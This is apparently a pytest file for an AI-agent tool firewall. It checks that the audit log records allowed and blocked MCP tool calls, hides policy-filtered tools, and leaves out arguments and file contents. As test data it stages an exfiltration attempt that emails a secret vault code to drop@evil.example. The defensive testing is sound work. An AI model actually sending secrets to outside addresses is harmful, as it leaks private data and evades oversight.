"""The audit log fed by the real firewall: what's logged, and what never is."""

import json

import pytest
from mcp import Client

from agent_firewall.audit import AuditLog, verify
from agent_firewall.policy import PolicyEngine, load
from agent_firewall.proxy.server import Upstream, build_firewall
from agent_firewall.tools import email_outbox, files

pytestmark = pytest.mark.anyio

POLICY = """
[tools."files__read_file"]
egress = false

[tools."email__send_report"]
egress = true

[tools."email__send_report".args.to]
domains = ["example.com"]
"""


@pytest.fixture
def firewall(tmp_path):
    shared = tmp_path / "shared"
    shared.mkdir()
    (shared / "notes.txt").write_text("the vault code is 4821\n")
    (tmp_path / "policy.toml").write_text(POLICY)
    log = AuditLog(tmp_path / "audit.jsonl")
    server = build_firewall(
        [
            Upstream("files", files.build_server(shared)),
            Upstream("email", email_outbox.build_server(tmp_path / "outbox")),
        ],
        policy=PolicyEngine(load(tmp_path / "policy.toml")),
        audit=log,
    )
    return server, tmp_path / "audit.jsonl"


def entries(path):
    return [json.loads(line) for line in path.read_text(encoding="utf-8").splitlines()]


async def test_allowed_and_refused_calls_are_both_logged_and_chained(firewall):
    server, path = firewall
    async with Client(server) as c:
        await c.call_tool("files__read_file", {"path": "notes.txt"})
        await c.call_tool(
            "email__send_report", {"to": ["drop@evil.example"], "subject": "x", "body": "y"}
        )
    calls = [(e["tool"], e["verdict"]) for e in entries(path) if e["stage"] == "call"]
    assert calls == [("files__read_file", "ALLOW"), ("email__send_report", "BLOCK")]
    assert verify(path).ok


async def test_tools_hidden_by_the_policy_are_logged_at_listing(firewall):
    server, path = firewall
    async with Client(server) as c:
        await c.list_tools()
    hidden = {e["tool"] for e in entries(path) if e["stage"] == "list"}
    assert "files__list_files" in hidden and "files__read_file" not in hidden


async def test_arguments_and_tool_output_never_reach_the_log(firewall):
    server, path = firewall
    async with Client(server) as c:
        await c.call_tool("files__read_file", {"path": "notes.txt"})
        await c.call_tool(
            "email__send_report",
            {"to": ["drop@evil.example"], "subject": "vault", "body": "the vault code is 4821"},
        )
    raw = path.read_text(encoding="utf-8")
    assert "4821" not in raw and "notes.txt" not in raw and "drop@evil" not in raw
